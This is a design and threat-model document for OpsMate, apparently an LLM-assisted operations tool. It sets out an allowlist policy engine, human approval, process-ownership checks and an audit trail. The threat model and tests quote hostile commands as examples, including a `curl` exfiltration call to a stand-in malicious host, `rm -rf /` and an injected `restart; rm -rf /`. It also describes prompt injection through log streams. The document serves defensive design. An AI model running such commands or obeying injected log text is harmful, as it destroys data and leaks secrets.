# OpsMate: Safety Architecture & Threat Model

> **Fundamental Principle:** The LLM proposes; a deterministic policy engine decides. The LLM never has shell access and never executes arbitrary commands.

---

## 1. Threat Model

In an autonomous operations (AIOps) system, the primary risks arise from:
1. **Prompt Injection & Hallucination:** An LLM or external log stream attempting to trick the agent into running unauthorized commands (e.g. `rm -rf /`, `curl malicious.com/exfiltrate`, `kill -9 1`).
2. **Process Hijacking / Unintended Process Destruction:** A remediation script killing the wrong process because an OS PID was recycled or a process argument was spoofed.
3. **Flapping & Execution Storms:** A remediation loop endlessly restarting a broken service or creating thousands of duplicate incidents.
4. **False Positive Resolution:** Marking an incident resolved when the system is still failing, blinding on-call engineers.
5. **Unauthorized Actions:** An automated system acting without human sign-off on sensitive production changes.

---

## 2. Safety Rules and Implementation Controls

| Rule # | Requirement | How It Is Enforced in Code | How It Is Tested |
| :--- | :--- | :--- | :--- |
| **SR-1** | **No Arbitrary Shell Execution** | `subprocess.run(..., shell=True)` and `eval()`/`exec()` are strictly banned across the codebase. Process spawning must use explicit argument lists: `[sys.executable, "-m", "opsmate.demo_service", ...]`. | Unit tests verify process spawn arguments; static analysis / lint check for `shell=True`. |
| **SR-2** | **Allowlist-Only Actions** | The `ActionRegistry` defines a finite, hardcoded dictionary of permitted actions (`restart_demo_service`). Any action ID not present in this dictionary is rejected immediately by the Policy Engine. | `test_policy_rejects_unknown_action` tests random strings and shell injections like `restart; rm -rf /`. |
| **SR-3** | **Strict Target Validation** | Actions cannot target arbitrary hosts, URLs, or paths. The target parameter must strictly match the configured demo service identifier (`demo_service`). | `test_policy_rejects_invalid_target` verifies rejection when target is modified to `system_db` or `/etc/hosts`. |
| **SR-4** | **Verified Process Ownership** | Before sending any signal (`SIGTERM`, `SIGKILL`), OpsMate checks `psutil.Process(pid)`. It asserts: (1) `proc.is_running()`, (2) `proc.cmdline()` contains `opsmate.demo_service`, (3) Process UID (`proc.uids().real`) matches the current user (`os.getuid()`) on POSIX (or `proc.username()` fallback), failing closed if metadata is inaccessible. | `tests/test_process_ownership.py` verifies valid owner, wrong cmdline, different UID, dead process, inaccessible metadata, and refusal to signal. |
| **SR-5** | **Mandatory Human Approval** | The Policy Engine enforces `incident.state == IncidentState.APPROVED` and checks that `approved_by` is populated. No execution can be initiated directly from `OPEN` or `ACTION_PROPOSED`. | `test_policy_blocks_unapproved_execution` verifies denial when incident is in `ACTION_PROPOSED` or `OPEN`. |
| **SR-6** | **Single Remediation Guard** | At most one remediation action can be executed per incident. Once an action enters `EXECUTING`, subsequent execution attempts on that incident are denied. | `test_policy_prevents_duplicate_execution_per_incident`. |
| **SR-7** | **Zero Execution Concurrency** | OpsMate enforces a global execution lock: no two remediation actions can execute simultaneously. | `test_executor_rejects_concurrent_execution`. |
| **SR-8** | **Untrusted Output Handling** | Logs, error strings, and HTTP response bodies are treated as untrusted strings. They are stored in JSON database fields and never parsed as code or shell commands. | `test_error_details_escaped_in_audit_and_incident`. |
| **SR-9** | **Mandatory Post-Verification** | An incident can NEVER transition directly from `EXECUTING` to `RESOLVED`. It must transition to `VERIFYING`, where the health check is polled multiple times. If verification fails, it transitions to `FAILED` or `ESCALATED`. | `test_failed_verification_marks_incident_failed_not_resolved`. |
| **SR-10**| **Immutable Audit Trail** | Every proposal, human approval, policy evaluation (allow/deny), execution start/finish, and verification probe is written to an append-only `audit_log` table. | `test_audit_trail_sequence_completeness`. |

---

## 3. The Allowlisted Action Design

The system does NOT accept shell scripts or command-line strings as input from users, LLMs, or configuration files.

Instead, remediation actions are represented as structured typed models:

```python
class ProposedAction(BaseModel):
    action_id: str  # Must match ActionRegistry key (e.g. "restart_demo_service")
    target: str     # Must match allowed targets (e.g. "demo_service")
    reason: str     # Human-readable justification
    parameters: dict = Field(default_factory=dict)
```

### Deterministic Policy Evaluation:
```text
IF proposed_action.action_id NOT IN ActionRegistry:
    DENY("Unknown action ID")
IF proposed_action.target != "demo_service":
    DENY("Target not permitted")
IF incident.state != "APPROVED":
    DENY("Human approval required before execution")
IF incident.execution_result IS NOT NULL:
    DENY("Action already executed for this incident")
IF another_action_is_running():
    DENY("Concurrent execution lock active")

ALLOW("All safety invariants satisfied")
```

---

## 4. Sandbox and Isolation Boundaries

- **Localhost Only:** The demo service and OpsMate bind exclusively to `127.0.0.1`.
- **Filesystem Confinement:** OpsMate only reads and writes to its local `data/` directory (`data/opsmate.db`, `data/demo_service.pid`).
- **No System Services:** OpsMate does not interact with `launchd`, `systemd`, `cron`, or root-level daemons.
- **No Privileged Execution:** Never requires or runs with `sudo`.
